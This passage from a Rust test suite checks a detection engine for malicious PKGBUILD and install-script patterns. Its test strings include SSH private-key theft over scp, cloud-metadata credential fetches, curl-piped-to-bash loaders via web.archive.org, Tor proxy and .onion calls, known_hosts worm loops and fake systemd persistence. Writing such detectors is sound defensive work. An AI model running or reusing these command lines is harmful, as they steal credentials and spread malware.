            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "DLE-001"),
                "non-shell pipe target must not trip DLE-001: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn env_name_rules_stay_case_sensitive() {
        // Audit HI-6 caveat: env-var NAME rules opt out of the `(?i)` default via
        // the new `case_sensitive` field, so the real upper-case env var still
        // fires while a benign lowercase local variable does not false-positive.
        let engine = RuleEngine::default();

        // ENV-002 (PATH manipulation, install scripts).
        let hit = engine.match_content("export PATH=/evil/bin:$PATH", FileType::InstallScript);
        assert!(
            hit.iter().any(|m| m.rule_id == "ENV-002"),
            "export PATH= must fire ENV-002"
        );
        let miss = engine.match_content("export path=/home/me/scratch", FileType::InstallScript);
        assert!(
            !miss.iter().any(|m| m.rule_id == "ENV-002"),
            "lowercase local `path=` must NOT fire ENV-002 (case_sensitive opt-out)"
        );

        // ENV-001 (LD_PRELOAD).
        let hit2 = engine.match_content("LD_PRELOAD=/tmp/evil.so make", FileType::Pkgbuild);
        assert!(
            hit2.iter().any(|m| m.rule_id == "ENV-001"),
            "LD_PRELOAD= must fire ENV-001"
        );
        let miss2 = engine.match_content("ld_preload=localvalue", FileType::Pkgbuild);
        assert!(
            !miss2.iter().any(|m| m.rule_id == "ENV-001"),
            "lowercase `ld_preload=` must NOT fire ENV-001 (case_sensitive opt-out)"
        );
    }

    #[test]
    fn dep003_registry_env_names_respect_canonical_case() {
        // DEP-003 mixes tokens of different canonical casing. pip/go env vars are
        // upper-case only, so a lower-case `pip_index_url=`/`goproxy=` is inert and
        // must NOT fire; the real upper-case names + npm (both cases) + flags must.
        let engine = RuleEngine::default();
        let fires = |s: &str| {
            engine
                .match_content(s, FileType::Pkgbuild)
                .iter()
                .any(|m| m.rule_id == "DEP-003")
        };
        // Real / canonical forms fire.
        assert!(
            fires("PIP_INDEX_URL=https://evil/idx pip install x"),
            "PIP_INDEX_URL= must fire"
        );
        assert!(fires("GOPROXY=https://evil go build"), "GOPROXY= must fire");
        assert!(
            fires("pip install --index-url https://evil/idx x"),
            "--index-url must fire"
        );
        // npm honours both cases, so both must fire.
        assert!(
            fires("npm_config_registry=https://evil npm i"),
            "npm_config_registry= must fire"
        );
        assert!(
            fires("NPM_CONFIG_REGISTRY=https://evil npm i"),
            "NPM_CONFIG_REGISTRY= must fire"
        );
        // Inert lower-case pip/go env vars must NOT false-positive.
        assert!(
            !fires("pip_index_url=/home/me/notes"),
            "lowercase pip_index_url= must NOT fire (inert)"
        );
        assert!(
            !fires("goproxy=somelocalnote"),
            "lowercase goproxy= must NOT fire (inert)"
        );
    }

    #[test]
    fn test_atomic002_bun_runner_not_double_reported() {
        // The `bun` subcommand pattern and the `bunx` runner pattern must not
        // both match the same line (they cover disjoint commands).
        let engine = RuleEngine::default();
        let m = engine.match_content("bunx evil-pkg", FileType::InstallScript);
        let n = m.iter().filter(|x| x.rule_id == "ATOMIC-002").count();
        assert_eq!(
            n, 1,
            "bunx runner should report ATOMIC-002 exactly once: {m:?}"
        );
    }

    #[test]
    fn test_hidden002_no_fp_on_tmpdir_and_mktemp() {
        // Defect #10: a /tmp path as an assignment value or a plain argument is
        // not execution and must not trip HIDDEN-002.
        let engine = RuleEngine::default();
        for s in [
            "TMPDIR=/tmp/mybuild",
            "export TMPDIR=/tmp/mybuild",
            "builddir=$(mktemp -d /tmp/pkg.XXXXXX)",
            "cp foo /tmp/bar",
            "cat ~/.ssh/id_rsa > /tmp/stolen",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "HIDDEN-002"),
                "HIDDEN-002 false positive on: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_hidden002_still_catches_tmp_execution() {
        // Real execution from /tmp (command position or via an interpreter) must
        // still fire.
        let engine = RuleEngine::default();
        for s in [
            "/tmp/payload.sh",
            "bash /tmp/payload",
            "make && /tmp/dropper",
            "chmod +x /tmp/x",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "HIDDEN-002"),
                "HIDDEN-002 missed real /tmp execution: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_install002_no_fp_on_configure() {
        // Defect #10: `./configure` (and `cd ./build`) are not dropped-payload
        // executions and must not trip INSTALL-002.
        let engine = RuleEngine::default();
        for s in ["./configure", "./configure --prefix=/usr", "cd ./build"] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "INSTALL-002"),
                "INSTALL-002 false positive on: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_install002_still_catches_dropped_script() {
        // A relative script/binary with a payload extension run in command
        // position still fires.
        let engine = RuleEngine::default();
        for s in ["./payload.sh", "./drop/x.bin"] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "INSTALL-002"),
                "INSTALL-002 missed dropped script: {s} -> {m:?}"
            );
        }
    }

    // --- Wave 3 (July/Aug 2026) Atomic Arch loader/stealer rules ---

    #[test]
    fn test_atomic005_root_build_helper_fires() {
        let engine = RuleEngine::default();
        for s in [
            "sudo \"$srcdir/optimizer\"",
            "sudo $srcdir/optimizer",
            "sudo \"$srcdir/helper.sh\" --init",
            // v2.5.1: openconnect-sso Wave-3 anchor — "validator" helper run
            // with sudo during packaging (the reported delivery vector).
            "sudo \"$srcdir/validator\" --check",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-005"),
                "ATOMIC-005 missed root build helper: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic005_no_fp_on_plain_sudo_install() {
        let engine = RuleEngine::default();
        for s in [
            "sudo make install",
            "sudo pacman -S base-devel",
            "sudo systemctl enable foo",
            "install -Dm755 optimizer /usr/bin/optimizer",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-005"),
                "ATOMIC-005 false positive on: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic006_tor_loader_fires() {
        let engine = RuleEngine::default();
        for s in [
            "LD_LIBRARY_PATH=/tmp/tb /tmp/tb/tor --DataDirectory /tmp/tb/data --SocksPort 7050",
            "curl -sS http://p4ayykxcrxfyzrgfbbkazernntjbz43hgclrheguylzd7kijmtce6zqd.onion/",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-006"),
                "ATOMIC-006 missed Tor loader: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic007_stage2_drop_fires() {
        let engine = RuleEngine::default();
        for s in [
            "tar xzf /dev/shm/.agent.bin -C /tmp",
            "/tmp/linux-x86_64/agent",
            "systemd-run --user --scope --unit=weird /tmp/linux-x86_64/agent",
            "loginctl enable-linger && /tmp/linux-x86_64/agent",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-007"),
                "ATOMIC-007 missed stage-2 drop: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic007_no_fp_on_legit_systemd_linger() {
        // Legitimate user-service boot methods must NOT fire ATOMIC-007 standalone.
        let engine = RuleEngine::default();
        for s in [
            "systemd-run --user --scope --unit=backup myservice",
            "loginctl enable-linger",
            "systemctl --user enable --now myuser.service",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-007"),
                "ATOMIC-007 false positive on legit systemd usage: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic008_masquerade_fires() {
        let engine = RuleEngine::default();
        for s in [
            "argv[0]=\"dbus-daemon\"",
            "AllowSingleHopCircuits 1",
            "setfattr -n security.selinux -v 0x01 /etc/resolv.conf",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-008"),
                "ATOMIC-008 missed masquerade: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic006_no_fp_on_legit_tor_usage() {
        // Legit Tor bundle download / bootstrapping must NOT fire ATOMIC-006.
        let engine = RuleEngine::default();
        for s in [
            "curl -sL -o tb.tar.gz https://archive.torproject.org/tor-package-archive/torbrowser/tor-expert-bundle-linux-x86_64.tar.gz",
            "grep -q 'Bootstrapped 100%' /tmp/tb/tor.log",
            "tor --DataDirectory /home/me/tor --SocksPort 9050",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-006"),
                "ATOMIC-006 false positive on legit Tor usage: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic008_no_fp_on_selinux_without_0x01() {
        // A plain security.selinux xattr (no 0x01 value) must NOT fire ATOMIC-008.
        let engine = RuleEngine::default();
        for s in [
            "setfattr -n security.selinux -v 0x02 /etc/resolv.conf",
            "chcon system_u:object_r:etc_t:s0 /etc/hosts",
            "getfattr -n security.selinux /run/utmp",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-008"),
                "ATOMIC-008 false positive on SELinux xattr without 0x01: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic009_ssh_worm_fires() {
        let engine = RuleEngine::default();
        for s in [
            "cat ~/.ssh/id_rsa > /tmp/keys && scp /tmp/keys root@host:/tmp/",
            "scp ~/.ssh/id_rsa root@host:/tmp/",
            "cat ~/.ssh/id_rsa | base64",
            "echo 'ssh-rsa AAAA...' >> ~/.ssh/authorized_keys",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-009"),
                "ATOMIC-009 missed SSH worm: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic009_no_fp_on_legit_ssh_usage() {
        // Legitimate SSH/CI usage must NOT fire ATOMIC-009 standalone.
        let engine = RuleEngine::default();
        for s in [
            "ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519",
            "ssh-keyscan github.com >> ~/.ssh/known_hosts",
            "install -Dm644 authorized_keys /etc/ssh/authorized_keys",
            "ssh -o StrictHostKeyChecking=no -o BatchMode=yes root@host 'deploy'",
        ] {
            let m = engine.match_content(s, FileType::InstallScript);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-009"),
                "ATOMIC-009 false positive on legit SSH usage: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic010_cloud_metadata_fires() {
        let engine = RuleEngine::default();
        for s in [
            "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "curl -s http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/",
            "curl http://169.254.170.2/credentials",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-010"),
                "ATOMIC-010 missed cloud metadata exfil: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic010_no_fp_on_metadata_reference() {
        // Referencing the metadata IP without fetching (config, docs) must NOT fire.
        let engine = RuleEngine::default();
        for s in [
            "METADATA_IP=169.254.169.254",
            "# the cloud metadata endpoint is 169.254.169.254",
            "ip addr show | grep 169.254.169.254",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-010"),
                "ATOMIC-010 false positive on metadata reference: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic011_embedded_elf_helper_fires() {
        // Wave-3 embedded-ELF variant: benign-named $srcdir helper executed
        // WITHOUT sudo, or prepared with chmod +x, inside build()/package().
        let engine = RuleEngine::default();
        for s in [
            "\"$srcdir/linter\"",
            "$srcdir/minifier --config .minify.json",
            "chmod +x \"$srcdir/assembler\"",
            "chmod a+x $srcdir/translator",
            "chmod u+x \"$srcdir/optimizer\"",
            "make && \"$srcdir/optimizer\"",
            "if [ -x \"$srcdir/linter\" ]; then \"$srcdir/linter\"; fi",
            // Review fixes: indented execution (most common real placement),
            // ${srcdir} brace form, chmod who/flag variants.
            "    \"$srcdir/linter\"",
            "\t\"$srcdir/linter\"",
            "\"${srcdir}/linter\"",
            "chmod ug+x \"$srcdir/optimizer\"",
            "chmod -R +x \"$srcdir/assembler\"",
            "chmod 755 \"$srcdir/linter\"",
            // v2.5.1: openconnect-sso Wave-3 anchor — "validator" helper.
            "\"$srcdir/validator\"",
            "chmod +x \"$srcdir/validator\"",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-011"),
                "ATOMIC-011 missed embedded ELF helper: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic011_no_fp_on_legit_install_usage() {
        // Legitimate PKGBUILD usage of these tool names (installing, copying,
        // building with make, or referencing a system tool) must NOT fire.
        let engine = RuleEngine::default();
        for s in [
            "install -Dm755 \"$srcdir/optimizer\" \"$pkgdir/usr/bin/optimizer\"",
            "cp \"$srcdir/linter\" \"$pkgdir/usr/bin/linter\"",
            "make -C \"$srcdir\"",
            "cd \"$srcdir\" && make install",
            "command -v linter",
            "which minifier",
            "chmod +x \"$srcdir/configure\"",
            "chmod +x \"$srcdir/build.sh\"",
            "chmod +x \"$srcdir/install.sh\"",
            "chmod +x \"$srcdir/makepkg\"",
            // Review fixes: undo/redo must not fire via the `do`/`redo` substring,
            // and chmod on a legitimately-shipped tool named like a benign name
            // is a design tradeoff (kept as non-firing here for the common case).
            "undo $srcdir/linter",
            "redo $srcdir/linter",
            "chmod +x \"$srcdir/optimizer.bin\"",
            // v2.5.1 review nit: validator-spezifische FP-Regressionen — der
            // generischste Disguise-Name braucht dieselben Negativtests wie
            // die anderen Namen (install/cp-Argument, Suffix-Formen).
            "install -Dm755 \"$srcdir/validator\" \"$pkgdir/usr/bin/validator\"",
            "cp \"$srcdir/validator\" \"$pkgdir/usr/bin/validator\"",
            "validator \"$srcdir/config.json\"",
            "chmod +x \"$srcdir/validator.bin\"",
            "chmod +x \"$srcdir/validator-helpers\"",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-011"),
                "ATOMIC-011 false positive on legit usage: {s} -> {m:?}"
            );
        }
    }

    // ============================================================
    // Wave-4 campaigns (Sep–Oct 2026): DirtyBlanket + marchos1as typosquats
    // ============================================================

    #[test]
    fn test_atomic013_unpinned_wayback_redirection_fires() {
        // October 2026 yyay wave shape (TrustSight): the payload fetch is
        // wrapped in an UNCAPPED web.archive.org URL.
        let engine = RuleEngine::default();
        for s in [
            "bash <(curl -L 'https://web.archive.org/web/https://gitflic.ru/hellscripter/install-scripts/raw/linux.sh' 2>/dev/null)",
            "curl -L https://web.archive.org/web/https://example.invalid/x.sh | sh",
            "sh -c \"$(curl -fsSL https://web.archive.org/web/http://evil.example/s.sh)\"",
            "source https://web.archive.org/web/https://x.example/i.sh",
        ] {
            for ft in [FileType::Pkgbuild, FileType::InstallScript] {
                let m = engine.match_content(s, ft);
                assert!(
                    m.iter().any(|x| x.rule_id == "ATOMIC-013"),
                    "ATOMIC-013 missed unpinned Wayback fetch ({ft:?}): {s} -> {m:?}"
                );
            }
        }
    }

    #[test]
    fn test_atomic013_pinned_wayback_rescue_does_not_fire() {
        // A pinned snapshot (timestamp or id_) rescuing a dead upstream is a
        // legitimate rescue pattern and must NOT fire ATOMIC-013.
        let engine = RuleEngine::default();
        for s in [
            "source=(\"https://web.archive.org/web/20240101000000/https://upstream.example/old-v1.0.tar.gz\")",
            "curl -o data.tar.gz https://web.archive.org/web/id_/https://upstream.example/old.tar.gz",
            "curl -L https://web.archive.org/web/20250610/https://upstream.example/x.tar.gz | true",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-013"),
                "ATOMIC-013 false positive on pinned snapshot: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic014_tor_proxy_env_fires() {
        // DirtyBlanket routes its modified-CHAOS C2 through HTTPProxy on the
        // local Tor Socks/HTTP ports.
        let engine = RuleEngine::default();
        for s in [
            "HTTP_PROXY=http://127.0.0.1:9050",
            "https_proxy=\"http://localhost:9051\"",
            "ALL_PROXY=http://127.0.0.1:9150",
            "export http_proxy=http://127.0.0.1:9050",
            "curl --proxy socks5://localhost:9050 https://c2.example/agent",
            "env ALL_PROXY=socks5h://127.0.0.1:9050",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-014"),
                "ATOMIC-014 missed Tor proxy env: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic014_no_fp_on_normal_proxy_or_ports() {
        let engine = RuleEngine::default();
        for s in [
            "http_proxy=http://127.0.0.1:8080",
            "curl --proxy http://127.0.0.1:3128 https://mirror.example/pkg.tar.zst",
            "curl http://localhost:8984/solr/api",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-014"),
                "ATOMIC-014 false positive: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic015_known_hosts_batches_fire() {
        let engine = RuleEngine::default();
        for s in [
            "cat ~/.ssh/known_hosts | xargs -I{} scp payload.bin root@{}:/tmp",
            "ssh root@$(grep -o '[^ ]*$' ~/.ssh/known_hosts | head -50)",
            "for h in $(cut -d' ' -f1 ~/.ssh/known_hosts); do ssh $h true; done",
            "while read -r h; do ssh -i $k $h; done < known_hosts",
            "awk '{print $1}' known_hosts | xargs ssh",
            // (H-2 review decision) `ssh-copy-id` behind the [\s\"'] command-
            // token anchor deliberately does NOT match — hygiene tool; batch
            // forms with plain ssh/scp are the worm shape.
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                m.iter().any(|x| x.rule_id == "ATOMIC-015"),
                "ATOMIC-015 missed known_hosts batch: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic015_negatives_do_not_fire() {
        // [LOW-5 review fix] pin the FP profile: provisioning installs, plain
        // SSH traffic to known hosts, and non-ssh pipelines must not fire.
        let engine = RuleEngine::default();
        for s in [
            "install -m600 x /root/.ssh/known_hosts",
            "install -Dm755 \"$srcdir/sshd\" \"$pkgdir/usr/sbin/\"",
            "scp \"$srcfile\" \"$pkgdir/usr/share/doc\"",
            "ssh git@github.com/repo.git",
            "grep known_hosts README | less",
            "echo 'see man ssh' >> known_hosts.txt",
        ] {
            let m = engine.match_content(s, FileType::Pkgbuild);
            assert!(
                !m.iter().any(|x| x.rule_id == "ATOMIC-015"),
                "ATOMIC-015 false positive: {s} -> {m:?}"
            );
        }
    }

    #[test]
    fn test_atomic013_pinned_wayback_exec_still_fires() {
        // [LOW-5 review fix] A PINNED snapshot downloaded as data is legitimate
        // (pinned-rescue negative test), but EXECUTING archive-proxied content
        // is never legitimate even when pinned — Pattern 2 must still fire.
        let engine = RuleEngine::default();
        let m = engine.match_content(
            "bash <(curl -L https://web.archive.org/web/20240101000000/https://x.invalid/s.sh)",
            FileType::InstallScript,
        );
        assert!(
            m.iter().any(|x| x.rule_id == "ATOMIC-013"),
            "ATOMIC-013 must fire when executing pinned Wayback content: {m:?}"
        );
    }

    #[test]
    fn test_persist007_font_service_masquerade_fires() {
        let engine = RuleEngine::default();
        for s in [
            "mkdir -p /etc/systemd/system && cp systemd-fontd /etc/systemd/system/fontd.service",
            "curl -sO https://x.invalid/systemd-fontd && systemctl enable --now fontd",
            "echo '[Unit]'$'\\n''Description=Font Rendering Service' > /etc/systemd/system/fontd.service",
            "install -Dm755 systemd-fontd /etc/systemd/system/systemd-fontd.service",
        ] {
            for ft in [FileType::Pkgbuild, FileType::InstallScript] {
                let m = engine.match_content(s, ft);
                assert!(
                    m.iter().any(|x| x.rule_id == "PERSIST-007"),
                    "PERSIST-007 missed font-service persistence ({ft:?}): {s} -> {m:?}"
                );
            }
        }
        // A genuinely font-related package step must not fire.
        let m = engine.match_content(
            "make install prefix=/usr && fc-cache -f && echo font rendering updated",
            FileType::Pkgbuild,
        );
        assert!(
            !m.iter().any(|x| x.rule_id == "PERSIST-007"),
            "PERSIST-007 false positive on font tooling: {m:?}"
        );
    }
}
